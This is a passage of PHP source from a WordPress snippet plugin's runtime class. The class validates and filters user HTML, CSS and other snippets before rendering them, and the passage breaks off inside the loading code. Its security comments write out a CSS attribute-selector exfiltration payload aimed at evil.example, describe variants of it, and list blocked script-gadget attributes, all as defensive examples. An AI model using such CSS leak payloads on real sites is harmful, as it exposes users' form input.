<?php
/** Front-end rendering of explicitly published revisions only. */
declare(strict_types=1);

namespace SnipTidy;

// SnipTidy beta.1: block direct file access (WordPress.org guideline).
defined( 'ABSPATH' ) || exit;

// phpcs:disable WordPress.DB.DirectDatabaseQuery -- SnipTidy stores snippets in its own transactional custom tables; WordPress has no API or cache for them. All values go through $wpdb->prepare().

final class Runtime {
	public const OPTION = 'sniptidy_emergency';

	/** SnipTidy beta.1: sanitized request method (WordPress.org input-sanitizing rule). */
	public static function method(): string {
		return isset( $_SERVER['REQUEST_METHOD'] ) ? strtoupper( sanitize_key( wp_unslash( $_SERVER['REQUEST_METHOD'] ) ) ) : '';
	}

	public static function emergency(): bool {
		return ( defined( 'SNIPTIDY_SAFE_MODE' ) && SNIPTIDY_SAFE_MODE )
			|| wp_is_recovery_mode() || (bool) get_option( self::OPTION, false );
	}

	public static function validate( string $language, string $source ): true|\WP_Error {
		if ( '' === trim( $source, " \t\n\r\f\v" ) ) {
			return new \WP_Error( 'sniptidy_empty', __( 'This draft is empty. Add code to preview or activate it. Turn off Live Output to remove an earlier version.', 'sniptidy' ), array( 'status' => 422 ) );
		}
		if ( strlen( $source ) > 262144 || ! preg_match( '//u', $source ) ) {
			return new \WP_Error( 'sniptidy_empty', __( 'Enter valid UTF-8 content up to 256 KiB.', 'sniptidy' ), array( 'status' => 422 ) );
		}
		if ( 'js' === $language ) {
			$actions = DomActions::parse( $source );
			return is_wp_error( $actions ) ? $actions : true;
		}
		if ( 'text' === $language ) {
			return true;
		}
		if ( 'html' === $language && str_contains( $source, '<?' ) ) {
			$line = 1 + substr_count( strstr( $source, '<?', true ), "\n" );
			return new \WP_Error( 'sniptidy_html_php', sprintf( 
			/* translators: Source line number. */
			__( 'Line %d contains PHP in HTML. Select PHP or remove the PHP tags. Nothing was published.', 'sniptidy' ), $line ), array( 'status' => 422, 'line' => $line ) );
		}
		if ( 'html' === $language ) {
			return self::markup( $source );
		}
		if ( 'php' === $language ) {
			$result = PhpOutput::compile( $source );
			return is_wp_error( $result ) ? $result : true;
		}
		if ( 'css' === $language ) {
			$line = 1;
			$reason = __( 'Check braces and use simple selectors and supported CSS declarations.', 'sniptidy' );
			if ( self::css( $source, $line, $reason ) ) {
				return true;
			}
			return new \WP_Error(
				'sniptidy_css',
				sprintf( 
			/* translators: 1: Source line number. 2: CSS validation message. */
			__( 'CSS line %1$d: %2$s', 'sniptidy' ), $line, $reason ),
				array( 'status' => 422, 'line' => $line )
			);
		}
		return new \WP_Error( 'sniptidy_unsupported', __( 'This language is draft only. Nothing was published.', 'sniptidy' ), array( 'status' => 422 ) );
	}

	public static function allowed_html(): array {
		$tags = explode( ' ', 'article aside section header footer nav main audio source div h1 h2 h3 h4 h5 h6 p hr blockquote pre ul ol li dl dt dd figure figcaption details summary a strong em b i u s mark small span code kbd samp var sub sup abbr cite q time br wbr img iframe table caption thead tbody tfoot tr th td colgroup col picture video label button svg path circle rect line polyline polygon g title' );
		$allowed = array_fill_keys( $tags, array_fill_keys( array( 'id', 'style', 'class', 'title', 'data-*', 'aria-label', 'lang', 'dir', 'tabindex', 'hidden', 'role' ), true ) );
		foreach ( array(
			'a'=>'href target rel', 'blockquote'=>'cite', 'img'=>'src alt width height loading srcset','audio'=>'src controls muted loop','source'=>'src srcset type','details'=>'open','ol'=>'start type',
			'iframe'=>'src width height loading allowfullscreen', 'video'=>'src controls width height muted loop playsinline poster',
			'th'=>'colspan rowspan scope', 'td'=>'colspan rowspan', 'label'=>'for', 'button'=>'type',
			'svg'=>'viewbox width height fill stroke', 'path'=>'d fill stroke', 'g'=>'fill stroke',
			'circle'=>'cx cy r fill stroke', 'rect'=>'x y width height fill stroke',
			'line'=>'x1 x2 y1 y2 stroke', 'polygon'=>'points fill stroke', 'polyline'=>'points fill stroke'
		) as $name=>$attrs ) { $allowed[$name] += array_fill_keys( explode(' ', $attrs), true ); }
		$allowed['time']['datetime'] = true;
		return $allowed;
	}

	private static function normalize_markup( string $source ): string {
		return preg_replace_callback( '~<([a-z][a-z0-9]*)(?:[^"\'<>]|"[^"]*"|\'[^\']*\')*>~i', static function( $m ) {
			return preg_replace_callback( '~"[^"]*"|\'[^\']*\'|\s+(?:hidden|controls|allowfullscreen|muted|loop|playsinline|open)(?=\s+[^=\s]|/?>|\s+>)~i', static function( $v ) {
				$text = $v[0];
				if ( '"' === $text[0] || "'" === $text[0] ) {
					return str_replace(array('<','>'),array('&lt;','&gt;'),$text);
				}
				return $text . '="' . trim($text) . '"';
			}, $m[0] ) ?? $m[0];
		}, $source ) ?? $source;
	}

	private static function markup( string $source ): true|\WP_Error {
		$stack = array();
		$allowed = self::allowed_html();
		$line = 1;
		$fail = static function ( string $reason ) use ( &$line ) {
			return new \WP_Error( 'sniptidy_html', sprintf( 
			/* translators: 1: Source line number. 2: HTML validation message. */
			__( 'HTML line %1$d: %2$s', 'sniptidy' ), $line, $reason ), array( 'status' => 422, 'line' => $line ) );
		};
		$source = preg_replace_callback( '/<!--(?:(?!--).)*-->/s', static fn( $m ) => str_repeat( "\n", substr_count( $m[0], "\n" ) ), $source );
		if ( null === $source ) { return $fail( __( 'Check the HTML comment.', 'sniptidy' ) ); }
		$source = self::normalize_markup( $source );
		$parts = explode( '<', $source );
		$line += substr_count( array_shift( $parts ), "\n" );
		foreach ( $parts as $part ) {
			if ( ! preg_match( '~^(/?)([a-z][a-z0-9]*)(?=\s|/|>)~i', $part, $match ) ) {
				return $fail( __( 'Expected an HTML tag. Use &lt; for literal less-than signs.', 'sniptidy' ) );
			}
			$tag = strtolower( $match[2] );
			if ( ! isset( $allowed[ $tag ] ) ) {
				return $fail( sprintf( 
			/* translators: HTML tag name. */
			__( 'Unsupported HTML element: %s.', 'sniptidy' ), $tag ) );
			}
			$pos = strlen( $match[0] );
			if ( $match[1] ) {
				if ( ! preg_match( '~\G\s*>~', $part, $end, 0, $pos ) || array_pop( $stack ) !== $tag ) {
					return $fail( __( 'Check the closing tag and nesting order.', 'sniptidy' ) );
				}
			} else {
				$seen = array();
				while ( preg_match( '~\G\s+([a-z][a-z0-9_-]*)\s*=\s*(["\x27])([^<>]*?)\2~i', $part, $attr, 0, $pos ) ) {
					$key = strtolower( $attr[1] );
					if ( isset( $seen[$key] ) ) { return $fail( sprintf( 
			/* translators: Duplicate attribute name. */
			__( 'Duplicate attribute: %s.', 'sniptidy' ), $key ) ); }
					// SnipTidy beta.1 (SEC-05): framework directive attributes can turn plain markup into script gadgets.
					// SnipTidy beta.2: also block Bootstrap, Stimulus and other library attributes that can turn markup into script.
					if ( preg_match( '/^data-(?:wp-|bind|on|ng-|v-|x-|hx-|alpine|turbo|bs-|toggle|template|html|controller|action|trigger)/', $key ) ) {
						return $fail( sprintf(
			/* translators: Attribute name. */
			__( 'Attribute %s is reserved for scripts and is not allowed.', 'sniptidy' ), $key ) );
					}
					if ( ! isset( $allowed[$tag][$key] ) && ! preg_match( '/^(?:aria|data)-[a-z0-9_-]+$/D', $key ) ) {
						return $fail( sprintf( 
			/* translators: Unsupported attribute name. */
			__( 'Unsupported attribute: %s.', 'sniptidy' ), $key ) );
					}
					if ( 'style' === $key ) {
						$why = '';
						// SnipTidy beta.1 (SEC-01): decode entities first. Browsers decode u&#114;l( to url( before CSS parsing.
						$style = html_entity_decode( $attr[3], ENT_QUOTES | ENT_HTML5, 'UTF-8' );
						if ( preg_match( '/url\s*\(|expression\s*\(|image-set\s*\(|@import/i', $style ) || preg_match( '/url\s*\(/i', $attr[3] ) ) { return $fail( __( 'url() is not allowed in inline styles.', 'sniptidy' ) ); }
						if ( strpbrk( $style, '<>{}\\' ) !== false || ! self::declarations( $style, $line, $why ) ) {
							return $fail( $why ?: __( 'Unsupported inline style.', 'sniptidy' ) );
						}
					}
					if ('srcset' === $key) {
						foreach (explode(',',$attr[3]) as $candidate) {
							if (!preg_match('~^(?:https://[a-z0-9.-]+/|/(?!/)|(?=[a-z0-9]))[\w./%+-]+\.(?:png|gif|webp|jpe?g|avif)(?:\s+(?:\d+w|\d+(?:\.\d+)?x))?$~iD',trim($candidate))) return $fail('Use HTTPS or local image files in srcset.');
						}
					}
					if ( 'src' === $key || 'poster' === $key ) {
						$pattern = 'iframe' === $tag ? '~^https://(?:(?:www\.)?(?:youtube\.com|youtube-nocookie\.com)/embed/[a-z0-9_-]+|player\.vimeo\.com/video/[0-9]+)(?:\?[\w=&%.-]+)?$~iD' : '~^(?:https?://[a-z0-9.-]+/|/(?!/)|(?=[a-z0-9_.]))[\w./%?&=+#-]+$~iD';
						if ( ! preg_match( $pattern, $attr[3] ) ) { return $fail( 'iframe' === $tag ? 'Use https://player.vimeo.com/video/ID or a YouTube embed URL.' : 'Use a local media path or HTTPS media URL.' ); }
					}
					if ( 'cite' === $key && ! preg_match('~^https?://[\w./%?&=+#-]+$~iD',$attr[3]) ) { return $fail('Use HTTP(S) for cite.'); }
					if ( 'target' === $key && ! in_array($attr[3],array('_blank','_self'),true) ) { return $fail('Use _blank or _self.'); }
					if ( 'type' === $key && 'button' === $tag && 'button' !== $attr[3] ) { return $fail('Only type="button" is supported.'); }
					if ( in_array($key,array('fill','stroke'),true) && ! preg_match('/^(?:#[a-f0-9]{3,8}|[a-z]+)$/iD',$attr[3]) ) { return $fail('Use a literal SVG color.'); }
					if ( 'href' === $key && ! preg_match('~^(?:mailto:[\w.+-]+@[\w.-]+|tel:\+?[0-9 ()-]+)$~iD',$attr[3]) && ! preg_match( '~^(?:https?://[a-z0-9]|/(?!/)|#)[a-z0-9./?&=%_+#:-]*$~iD', $attr[3] ) ) {
						return $fail( __( 'Use an HTTP(S) URL, a root-relative path or a fragment link.', 'sniptidy' ) );
					}
					$seen[ $key ] = true;
					$pos += strlen( $attr[0] );
				}
				if ( in_array( $tag, array('iframe','img'), true ) && !isset($seen['src']) ) { return $fail('Missing media src.'); }
				if ( 'button' === $tag && !isset($seen['type']) ) { return $fail('Specify type="button".'); }
				$void = in_array( $tag, array( 'br', 'hr', 'wbr', 'img', 'col', 'source' ), true );
				if ( in_array($tag,array('path','circle','rect','line','polygon','polyline'),true) && preg_match('~\G\s*/>~',$part,$self,0,$pos) ) { $void = true; }
				if ( ! preg_match( $void ? '~\G\s*/?>~' : '~\G\s*>~', $part, $end, 0, $pos ) ) {
					if (preg_match('~\G\s+([\w-]+)(\s*=)?~',$part,$invalid,0,$pos)) {
						return $fail( isset($invalid[2]) ? 'Quote the value of '.$invalid[1].' and check the closing quote.' : 'Attribute '.$invalid[1].' needs a quoted value or is not a supported boolean attribute.' );
					}
					return $fail('Check the closing bracket for '.$tag.'.');
				}
				if ( ! $void ) {
					$block = preg_match( '/^(main|article|aside|section|header|footer|nav|div|h[1-6]|p|blockquote|pre|ul|ol|li|dl|dt|dd|figure|figcaption|details|summary)$/', $tag );
					if ( count( $stack ) >= 32 || ( $block && array_intersect( $stack, array( 'p', 'h1', 'h2', 'h3', 'h4', 'h5', 'h6' ) ) ) || ( 'a' === $tag && in_array( 'a', $stack, true ) ) ) {
						return $fail( __( 'Invalid or excessive HTML nesting.', 'sniptidy' ) );
					}
					$stack[] = $tag;
				}
			}
			$line += substr_count( $part, "\n" );
		}
		return $stack ? $fail( sprintf( 
			/* translators: HTML tag name. */
			__( 'Missing closing tag for %s.', 'sniptidy' ), end( $stack ) ) ) : true;
	}
	// Deliberately support a narrow CSS subset instead of guessing that arbitrary CSS is safe.
	public const EXTRA = 'display width height min-width max-width min-height max-height border border-top border-left border-right border-bottom outline outline-offset position top right bottom left inset opacity z-index transform transform-origin flex flex-flow flex-direction flex-wrap flex-grow flex-shrink flex-basis justify-content align-items align-self align-content gap row-gap column-gap box-shadow text-shadow padding-left padding-right padding-top padding-bottom margin-left margin-right margin-top margin-bottom grid-template-columns grid-template-rows grid-column grid-row box-sizing overflow overflow-x overflow-y visibility letter-spacing white-space transition cursor object-fit order content font text-transform vertical-align list-style list-style-type float clear aspect-ratio filter backdrop-filter pointer-events user-select word-break border-width border-style border-collapse text-overflow grid-area grid-template-areas place-items background-image background-size background-position background-repeat animation animation-name animation-duration animation-delay animation-fill-mode animation-iteration-count animation-direction animation-play-state animation-timing-function animation-composition animation-timeline -webkit-line-clamp -webkit-box-orient -webkit-backdrop-filter -webkit-user-select overflow-wrap scroll-behavior will-change clip-path mix-blend-mode isolation font-variant-numeric text-decoration-style margin-block inline-size container-type font-display unicode-range';

	private static function css( string $source, int &$line, string &$reason, int $depth = 0 ): bool {
		$plain = preg_replace_callback( '~/\*.*?\*/~s', static fn( $m ) => str_repeat( "\n", substr_count( $m[0], "\n" ) ), $source );
		if ( null !== $plain && preg_match( '~/\*|@(?:import|charset)\b~i', $plain, $bad, PREG_OFFSET_CAPTURE ) ) {
			$line += substr_count( substr( $plain, 0, $bad[0][1] ), "\n" );
			$reason = '/*' === $bad[0][0] ? 'Unclosed CSS comment.' : $bad[0][0] . ' is not allowed.';
			return false;
		}
		// SnipTidy beta.2 (SEC-02 follow-up): the beta.1 check only looked inside one rule, so the leak could be split
		// across rules (input[value^="a"]{animation-name:x} + @keyframes x{...url()...}, or @container style()).
		// Now any attribute-value selector anywhere plus url() anywhere in the same stylesheet is refused.
		if ( 0 === $depth && null !== $plain && preg_match( '~url\s*\(~i', $plain ) && preg_match( '~\[[^\]]*=~', $plain, $attr, PREG_OFFSET_CAPTURE ) ) {
			$line += substr_count( substr( $plain, 0, $attr[0][1] ), "\n" );
			$reason = __( 'Attribute value selectors cannot be used in a stylesheet that loads url(). Use a class selector instead.', 'sniptidy' );
			return false;
		}
		// SnipTidy beta.2: unicode-range with a font from another host can reveal typed characters. Allow it only for fonts on this site.
		if ( 0 === $depth && null !== $plain && preg_match( '~unicode-range~i', $plain ) && preg_match_all( '~url\s*\(\s*["\x27]?https://([a-z0-9.-]+)/~i', $plain, $hosts ) ) {
			$own = strtolower( (string) wp_parse_url( home_url(), PHP_URL_HOST ) );
			foreach ( $hosts[1] as $host ) {
				if ( strtolower( $host ) !== $own ) {
					$reason = __( 'unicode-range is only allowed with fonts hosted on this site.', 'sniptidy' );
					return false;
				}
			}
		}
		if ( $depth > 6 || preg_match( '~[<\\\\\x00]|/\*(?:(?!\*/).)*$~s', $source ) ) {
			if (preg_match('~[<\\\\\x00]~',$source,$hit,PREG_OFFSET_CAPTURE)) {
				$line += substr_count(substr($source,0,$hit[0][1]),"\n");
				$reason = 'Forbidden markup, null byte or CSS escape. Use literal Unicode in quoted content.';
				return false;
			}
			$reason = __( 'Check CSS comments, nesting and forbidden markup or escapes.', 'sniptidy' );
			return false;
		}
		$source = preg_replace_callback( '~/\*.*?\*/~s', static fn( $m ) => ' ' . str_repeat( "\n", substr_count( $m[0], "\n" ) ), $source );
		if ( null === $source ) { return false; }
		if ( '' === trim( $source ) ) { return true; }
		$offset = 0;
		$base = $line;
		while ( $offset < strlen( $source ) ) {
			$open = strpos( $source, '{', $offset );
			$head = substr( $source, $offset, false === $open ? null : $open - $offset );
			$line = $base + substr_count( substr( $head, 0, strspn( $head, " \t\n\r\f" ) ), "\n" );
			$key = trim( $head );
			if ( str_contains( $key, '}' ) ) { $reason = 'Unexpected closing brace (}).'; return false; }
			if ( false === $open ) { $reason = 'Missing opening brace ({).'; return '' === $key; }
			$level = 1;
			for ( $i = $open + 1; $i < strlen( $source ) && $level; ++$i ) {
				$level += (int) ( '{' === $source[$i] ) - (int) ( '}' === $source[$i] );
			}
			if ( $level ) { $reason = __( 'Missing closing brace.', 'sniptidy' ); return false; }
			$body = substr( $source, $open+1, $i-$open-2 );
			$base += substr_count( $head, "\n" );
			if ( preg_match( '~^@(?:(?:media|supports|container)\s*[\w\s():.,%/>=-]+|layer(?:\s+[\w.-]+)?|(?:-webkit-)?keyframes\s+[\w-]+)$~iD', $key ) ) {
				$line = $base;
				if ( ! self::css( $body, $line, $reason, $depth+1 ) ) { return false; }
			} else {
				if ( '@font-face' === strtolower( $key ) ) {
					$line = $base;
					if ( ! self::declarations( $body, $line, $reason, true ) ) { return false; }
					$base += substr_count( $body, "\n" );
					$offset = $i;
					continue;
				}
				if (preg_match('/^,|,\s*,|,$/',$key)) { $reason='Empty selector. Remove the extra comma.'; return false; }
				if ( ! preg_match( '~^[\w\s.#:,*+>\x7e\[\]="\x27()^$|%-]+$~uD', $key ) || ! self::balanced( $key ) ) {
					$reason = __( 'Check the selector or unsupported at-rule.', 'sniptidy' ); return false;
				}
				// SnipTidy beta.1 (SEC-02): an attribute-value selector plus an external url() can leak form values
				// (for example input[value^="a"] { background: url(https://evil.example/a) }). Block that combination.
				if ( preg_match( '/\[[^\]]*=/', $key ) && preg_match( '~url\s*\(~i', $body ) ) {
					$reason = __( 'Attribute value selectors cannot be combined with url(). Use a class selector instead.', 'sniptidy' );
					return false;
				}
				$line = $base;
				if ( '' !== trim( $body ) && ! self::declarations( $body, $line, $reason ) ) { return false; }
			}
			$base += substr_count( $body, "\n" );
			$offset = $i;
		}
		return true;
	}

	private static function balanced( string $value ): bool {
		$stack = array();
		$quote = '';
		for ( $i=0; $i<strlen( $value ); ++$i ) {
			$c = $value[$i];
			if ( $quote ) { if ( $quote === $c ) { $quote = ''; } continue; }
			if ( '"' === $c || "'" === $c ) { $quote = $c; }
			elseif ( '(' === $c || '[' === $c ) { $stack[] = '(' === $c ? ')' : ']'; }
			elseif ( ( ')' === $c || ']' === $c ) && array_pop( $stack ) !== $c ) { return false; }
		}
		return ! $stack && '' === $quote;
	}

	private static function declarations( string $source, int &$line, string &$reason, bool $font = false ): bool {
		$colors = '/^(?:#[0-9a-f]{3}(?:[0-9a-f]{3})?|red|green|blue|navy|black|white|gray|grey|teal|orange|purple|yellow|pink|coral|tomato|rebeccapurple|currentcolor)$/iD';
		$rules  = array(
			'color'            => $colors,
			'background'       => $colors,
			'background-color' => $colors,
			'border-color'     => $colors,
			'font-family'      => '~^[ ]*(?:[a-zA-Z][a-zA-Z0-9 -]{0,79}|"[a-zA-Z0-9 _-]{1,80}"|\x27[a-zA-Z0-9 _-]{1,80}\x27)(?:\s*,\s*(?:[a-zA-Z][a-zA-Z0-9 -]{0,79}|"[a-zA-Z0-9 _-]{1,80}"|\x27[a-zA-Z0-9 _-]{1,80}\x27)){0,9}$~D',
			'font-weight'      => '/^(?:normal|bold|[1-9]00)$/D',
			'line-height'      => '/^(?:normal|[12](?:[.][0-9]{1,2})?|3)$/D',
			'font-style'       => '/^(?:normal|italic)$/D',
			'text-align'       => '/^(?:left|right|center|start|end|justify)$/D',
			'text-decoration'  => '/^(?:none|(?:underline|line-through)(?:\s+(?:dotted|solid|double|dashed|wavy))?)$/D',
			'font-size'        => '/^(?:[1-9][0-9]?|1[0-9]{2}|200)px$/D',
			'border-radius'    => '/^(?:0|[0-9]{1,3}px)$/D',
			'padding'          => '/^(?:0|[0-9]{1,2}px)$/D',
			'margin'           => '/^(?:0|[0-9]{1,2}px)$/D',
		);
		$extra = explode( ' ', self::EXTRA );
		$next = $line;
		foreach ( explode( ';', $source ) as $pair ) {
			$line = $next + substr_count( substr( $pair, 0, strspn( $pair, " \t\n\r\f" ) ), "\n" );
			$next += substr_count( $pair, "\n" );
			if ( '' === trim( $pair ) ) { continue; }
			if ( stripos( $pair, '@import' ) !== false ) { $reason = '@import is not allowed.'; return false; }
			$decl = array_map( 'trim', explode( ':', $pair, 2 ) );
			$property = strtolower( $decl[0] );
			if ( count( $decl ) !== 2 || '' === $decl[1] ) {
				$reason = __( 'Expected property: value. Check the colon and semicolon.', 'sniptidy' ); return false;
			}
			if (str_contains($property,'{')) { $reason='Nested selectors are unsupported. Move the inner selector to its own rule.'; return false; }
			if (preg_match('~"[^"]*"(*SKIP)(*F)|\x27[^\x27]*\x27(*SKIP)(*F)|\s+[-\w]+\s*:(?!//)~',$decl[1])) { $reason='Missing semicolon after '.$property.'.'; return false; }
			$custom = preg_match( '/^--[\w-]+$/D', $property );
			if ( $font && 'src' === $property && str_contains($decl[1],',') ) {
				foreach (explode(',',$decl[1]) as $part) {
					if (!self::declarations('src:'.trim($part),$line,$reason,true)) return false;
				}
				continue;
			}
			if ( $font && 'src' === $property && preg_match( '~^(?:url\(\s*(["\x27]?)https://[a-z0-9.-]+/[\w./%-]+\.(?:woff2?|ttf|otf)\1\s*\)(?:\s+format\(["\x27][\w-]+["\x27]\))?|local\(["\x27][\w -]+["\x27]\))$~iD', $decl[1] ) ) { continue; }
			if ( ! isset( $rules[$property] ) && ! $custom && ! in_array( $property, $extra, true ) ) {
				$reason = sprintf( 
			/* translators: CSS property name. */
			__( 'Unsupported CSS property “%s”. See What is allowed.', 'sniptidy' ), substr( $property, 0, 60 ) ); return false;
			}
			$value = rtrim( preg_replace( '/!\s*important$/iD', '', $decl[1] ) );
			if ( in_array( strtolower( $value ), array('inherit','initial','unset','revert','revert-layer'), true ) ) { continue; }
			if ( in_array( $property, array('background','background-image'), true ) && preg_match( '~^url\(\s*(["\x27]?)(?:https://[a-z0-9.-]+/|/wp-content/)[\w./%-]+\.(?:png|jpe?g|webp|gif|avif)(?:\?[\w%=&.-]+)?\1\s*\)(?:\s+(?:no-repeat|repeat|center|left|right|top|bottom|cover|contain|/|#[a-f0-9]{3,8}))*$~iD', $value ) ) { continue; }
			if ('content' === $property && preg_match('~^(?:"[^"<>\\\\\r\n]*"|\\x27[^\\x27<>\\\\\r\n]*\\x27)$~uD',$value)) { continue; }
			if ( preg_match( '/url\s*\(/i', $value ) ) { $reason = 'Unsupported url(). Use an HTTPS image on background or an HTTPS font in @font-face.'; return false; }
			$reason = sprintf( 
			/* translators: CSS property name. */
			__( 'Check the value for %s.', 'sniptidy' ), $property );
			if ( ! preg_match( '~^[\w\s.,%#()+*/"\x27-]+$~D', $value ) || ! self::balanced( $value ) || str_contains( $value, '/*' ) ) { return false; }
			preg_match_all( '~([\w-]+)\s*\(~', strtolower( $value ), $names );
			if ( array_diff( $names[1], explode( ' ', 'color-mix oklch matrix scale3d perspective fit-content counter inset circle ellipse polygon var clamp calc min max rgb rgba hsl hsla translate translatex translatey translate3d rotate scale scalex scaley skew repeat minmax linear-gradient radial-gradient cubic-bezier steps blur brightness contrast saturate grayscale drop-shadow hue-rotate opacity invert sepia' ) ) ) { return false; }
			if ( $custom || ! isset( $rules[$property] ) || preg_match( '/^(var|clamp|calc|min|max)\(/i', $value ) ) { continue; }
			if ( in_array( $property, array( 'margin','padding','border-radius' ), true ) && preg_match( '~^(?:auto|-?[\d.]+(?:px|em|rem|%|vh|vw)?)(?:\s+(?:auto|-?[\d.]+(?:px|em|rem|%|vh|vw)?)){0,3}$~iD', $value ) ) { continue; }
			if ( 'font-size' === $property && preg_match( '~^[\d.]+(?:rem|em|%|vw|vh)$~iD', $value ) ) { continue; }
			if ( $rules[$property] === $colors && preg_match( '~^(?:transparent|(?:color-mix|oklch|rgba?|hsla?|linear-gradient|radial-gradient)\(.+\))$~iD', $value ) ) { continue; }
			if ( ! preg_match( $rules[$property], $value ) ) { return false; }
		}
		return true;
	}

	public static function media( string $device ): string {
		$width = max( 320, min( 1600, (int) get_option( 'sniptidy_breakpoint', 768 ) ) );
		return match ( $device ) {
			'mobile' => '(max-width: ' . ( $width - 1 ) . 'px)',
			'desktop' => '(min-width: ' . $width . 'px)',
			default => '',
		};
	}

	public static function literal_content(string $html): string {
		return implode('',array_map(static function($piece) {
			if (str_starts_with($piece,'<')) return $piece;
			return preg_replace('/(?<=\d)x(?=\d)/','&#120;',strtr($piece,array(
				'"'=>'&#34;', "'"=>'&#39;', '--'=>'&#45;&#45;', '...'=>'&#46;&#46;&#46;', '['=>'&#91;', ']'=>'&#93;'
			)));
		}, wp_html_split($html)));
	}

	private static function output_tags( string $source ): array {
		$allowed = self::allowed_html();
		preg_match_all( '/\s(aria-[a-z0-9_-]+)\s*=/i', $source, $attrs );
		$aria = array_fill_keys( array_map( 'strtolower', $attrs[1] ), true );
		foreach ( $allowed as &$attributes ) { $attributes += $aria; }
		return $allowed;
	}

	public static function formatted( string $language, string $source ): string {
		if ( 'php' === $language ) {
			$html = PhpOutput::compile( $source );
			return is_wp_error( $html ) ? '' : $html;
		}
		if ( 'text' === $language ) {
			return nl2br( esc_html( str_replace( '&', '&amp;', $source ) ), false );
		}
		$allowed = self::output_tags( $source );
		$source = preg_replace_callback( '/<!--(?:(?!--).)*-->/s', static fn($m) => str_contains(substr($m[0],4),'<') ? '' : $m[0], $source ) ?? '';
		$html = wp_kses( self::normalize_markup( $source ), $allowed, array( 'http', 'https', 'tel', 'mailto' ) );
		if ( stripos( $html, 'target' ) !== false ) {
			$tags = new \WP_HTML_Tag_Processor( $html );
			while ( $tags->next_tag('a') ) {
				if ( '_blank' === $tags->get_attribute('target') ) {
					$rel = preg_split('/\s+/', strtolower(trim((string)$tags->get_attribute('rel'))), -1, PREG_SPLIT_NO_EMPTY);
					$tags->set_attribute('rel',implode(' ',array_unique(array_merge(array_diff($rel,array('opener')),array('noopener','noreferrer')))));
				}
			}
			$html = $tags->get_updated_html();
		}
		return $html;
	}

	/** Only snippet-specific failures qualify. A normal targeting miss has no side effects. */
	public static bool $embed_styles = false;

	public static function checked_rules( object $row, bool $embed ): ?array {
		try {
			$settings = json_decode( $row->settings_json, true );
			$rules = is_array( $settings ) ? Placement::parse( $settings, $row->language ) : null;
			if ( ! $rules ) {
				Recovery::fail( $row, 'invalid_settings' );
				return null;
			}
			if ( ! $embed && 'shortcode' === $rules['position'] && 'all' !== $rules['device'] && Placement::matches( $rules ) ) {
				self::$embed_styles = true;
			}
			if ( $embed !== ( 'shortcode' === $rules['position'] ) ) {
				return null;
			}
			if ( ! Placement::matches( $rules ) ) {
				return null;
			}
			// SnipTidy beta.1 (PERF-01): a revision stamped with the current validator version was already
			// validated at publish time (or by the admin backfill). Revisions never change after they are written.
			$stamped = isset( $row->validator_version ) && SNIPTIDY_VALIDATOR === (string) $row->validator_version;
			if ( ! $stamped && true !== self::validate( $row->language, $row->source ) ) {
				Recovery::fail( $row, 'invalid_source' );
				return null;
			}
		} catch ( \Throwable ) {
			Recovery::fail( $row, 'runtime_error' );
			return null;
		}
		return $rules;
	}

	public static function output( object $row ): ?string {
		try {
			if ('php'===$row->language && isset($row->id)) {
				// Do not share output affected by request-specific filters.
				if ( has_filter( 'esc_html' ) || has_filter( 'home_url' ) || has_filter( 'option_blogname' ) ) {
					return self::formatted( 'php', $row->source );
				}
				// SnipTidy beta.1 (E3): wp_json_encode instead of serialize for the cache key.
				$key = hash( 'sha256', (string) wp_json_encode( array( 'text-v1', get_current_blog_id(), $row->id, $row->source, get_bloginfo('name'), home_url(), get_locale() ) ) );
				$value = wp_cache_get( $key, 'sniptidy_php' );
				if ( ! is_string( $value ) ) {
					$value = self::formatted( 'php', $row->source );
					wp_cache_set( $key, $value, 'sniptidy_php', 300 );
				}
				return $value;
			}
			// SnipTidy beta.1 (PERF-02): revisions are immutable, so the filtered HTML/text of a revision can be
			// reused across requests. Keyed by revision, source hash and validator version. Cached for one week.
			if ( isset( $row->id ) && in_array( $row->language, array( 'html', 'text' ), true ) ) {
				$key = 'sniptidy_o_' . md5( wp_json_encode( array( SNIPTIDY_VALIDATOR, get_current_blog_id(), (int) $row->id, $row->language, md5( $row->source ) ) ) );
				$value = wp_using_ext_object_cache() ? wp_cache_get( $key, 'sniptidy' ) : get_transient( $key );
				if ( ! is_string( $value ) ) {
					$value = self::formatted( $row->language, $row->source );
					if ( wp_using_ext_object_cache() ) {
						wp_cache_set( $key, $value, 'sniptidy', WEEK_IN_SECONDS );
					} else {
						set_transient( $key, $value, WEEK_IN_SECONDS );
					}
				}
				return $value;
			}
			return self::formatted( $row->language, $row->source );
		} catch ( \Throwable ) {
			Recovery::fail( $row, 'runtime_error' );
			return null;
		}
	}

	public static function compact_css( string $source ): string {
		$compact = preg_replace_callback( '~"[^"]*"|\'[^\']*\'|/\*.*?\*/|\s+~s',
			static fn( $m ) => in_array( $m[0][0], array('"', "'"), true ) ? $m[0] : ' ', $source );
		return trim( $compact ?? $source );
	}

	public static function load(): void {
		if ( is_admin() || wp_doing_ajax() || wp_doing_cron() || wp_is_json_request() || is_feed() || is_embed()
			|| ! Schema::ready() || self::emergency() || is_trackback() ) {
			return;
		}
		global $wpdb;
		$rows = $wpdb->get_results(
			$wpdb->prepare(
				"SELECT s.id AS snippet_id, s.lock_version, r.id, r.language, r.source, r.settings_json, r.validator_version FROM %i s INNER JOIN %i r ON r.id=s.active_id AND r.snippet_id=s.id
				WHERE s.status='active' ORDER BY s.id",
				$wpdb->prefix . 'sniptidy_snippets', $wpdb->prefix . 'sniptidy_revisions'
			)
		);
		$styles = array();
		foreach ( $rows ?: array() as $row ) {
			$rules = self::checked_rules( $row, false );
			if ( ! $rules ) {
				continue;
			}
			$handle = 'sniptidy-' . (int) $row->snippet_id;
			$revision = (int) $row->id;
			$query = self::media( $rules['device'] );
			if ( 'js' === $row->language ) {
				$actions = DomActions::parse( $row->source );
				if ( is_array( $actions ) ) {
					add_action( 'body' === $rules['position'] ? 'wp_body_open' : 'wp_footer', static function () use ( $actions, $query, $row ) {
						if ( ! self::emergency() ) {
							try {
								DomActions::script( $actions, $query, '', true );
							} catch ( \Throwable ) {
								Recovery::fail( $row, 'runtime_error' );
							}
						}
					} );
				}
				continue;
			}
			if ( 'css' === $row->language ) {
				$compact = self::compact_css( $row->source );
				$css = $query ? '@media ' . $query . ' {' . $compact . '}' : $compact;
				wp_register_style( $handle, false, array(), SNIPTIDY_VERSION );
				wp_add_inline_style( $handle, $css );
				$styles[ $rules['position'] ][ $handle ] = array( $css, $revision );
				if ( 'head' === $rules['position'] ) {
					// Queue only once the head actually opens. Otherwise WP prints late styles in the footer.
					add_action( 'wp_head', static function () use ( $handle ) {
						if ( ! self::emergency() ) {
